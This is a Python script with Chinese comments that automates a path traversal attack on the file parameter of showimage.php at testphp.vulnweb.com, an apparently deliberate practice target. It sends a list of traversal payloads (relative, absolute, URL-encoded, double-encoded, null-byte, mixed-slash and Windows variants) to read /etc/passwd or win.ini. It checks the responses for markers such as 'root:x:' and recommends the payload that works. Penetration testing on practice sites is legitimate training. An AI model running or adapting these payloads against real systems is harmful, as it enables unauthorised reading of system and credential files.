#!/usr/bin/env python3
"""测试路径遍历 payload 是否有效"""
import requests
import re

# 目标URL
base_url = "http://testphp.vulnweb.com/showimage.php"
original_url = f"{base_url}?file=./pictures/3.jpg"

print("="*80)
print("测试路径遍历 Payload 有效性")
print("="*80)

# 获取正常响应
print("\n[1] 获取正常响应...")
try:
    resp_normal = requests.get(original_url, timeout=5)
    print(f"  状态码: {resp_normal.status_code}")
    print(f"  响应长度: {len(resp_normal.content)} bytes")
    print(f"  Content-Type: {resp_normal.headers.get('Content-Type', 'N/A')}")
    is_image = 'image' in resp_normal.headers.get('Content-Type', '')
    print(f"  是否为图片: {'✅ 是' if is_image else '❌ 否'}")
except Exception as e:
    print(f"  ❌ 错误: {e}")
    exit(1)

# 测试各种 payload
payloads = [
    # 当前使用的 payload
    ("当前payload", "../../../../etc/passwd"),
    
    # 更智能的 payload
    ("相对路径1", "../../../../../etc/passwd"),
    ("相对路径2", "../../../../../../etc/passwd"),
    ("相对路径3", "../../../../../../../etc/passwd"),
    
    # 绝对路径
    ("绝对路径", "/etc/passwd"),
    
    # URL编码
    ("URL编码", "..%2F..%2F..%2F..%2Fetc%2Fpasswd"),
    
    # 双重编码
    ("双重编码", "..%252F..%252F..%252F..%252Fetc%252Fpasswd"),
    
    # NULL字节（PHP < 5.3）
    ("NULL字节", "../../../../etc/passwd%00"),
    
    # 混合斜杠
    ("混合斜杠", "....//....//....//etc/passwd"),
    
    # Windows路径（测试跨平台）
    ("Windows", "..\\..\\..\\..\\windows\\win.ini"),
]

print("\n[2] 测试各种 Payload...")
print("="*80)

successful_payloads = []

for name, payload in payloads:
    test_url = f"{base_url}?file={payload}"
    print(f"\n[测试] {name}")
    print(f"  Payload: {payload}")
    
    try:
        resp = requests.get(test_url, timeout=5)
        content = resp.text
        
        # 检测成功标志
        success_indicators = [
            ('root:x:', 'root用户'),
            ('daemon:', 'daemon用户'),
            ('/bin/bash', 'bash shell'),
            ('/bin/sh', 'sh shell'),
            ('nobody:', 'nobody用户'),
        ]
        
        found_indicators = []
        for indicator, desc in success_indicators:
            if indicator in content:
                found_indicators.append(desc)
        
        if found_indicators:
            print(f"  ✅ 成功！检测到: {', '.join(found_indicators)}")
            print(f"  响应长度: {len(content)} bytes")
            print(f"  前100字符: {content[:100]}")
            successful_payloads.append((name, payload))
        else:
            # 检查是否还是返回图片
            is_still_image = 'image' in resp.headers.get('Content-Type', '')
            if is_still_image:
                print(f"  ❌ 失败 - 仍然返回图片")
            else:
                print(f"  ⚠️  未知 - 响应长度: {len(content)} bytes")
                if len(content) < 500:
                    print(f"  响应内容: {content[:200]}")
    
    except Exception as e:
        print(f"  ❌ 错误: {e}")

print("\n" + "="*80)
print("测试总结:")
print("="*80)

if successful_payloads:
    print(f"\n✅ 找到 {len(successful_payloads)} 个有效 payload:")
    for name, payload in successful_payloads:
        print(f"  - {name}: {payload}")
    
    print("\n推荐使用:")
    best = successful_payloads[0]
    print(f"  {best[1]}")
else:
    print("\n❌ 所有 payload 都失败了！")
    print("\n可能的原因:")
    print("  1. 网站已修复此漏洞")
    print("  2. 有WAF/过滤器拦截")
    print("  3. 需要更复杂的绕过技巧")
    print("  4. 文件路径不正确")
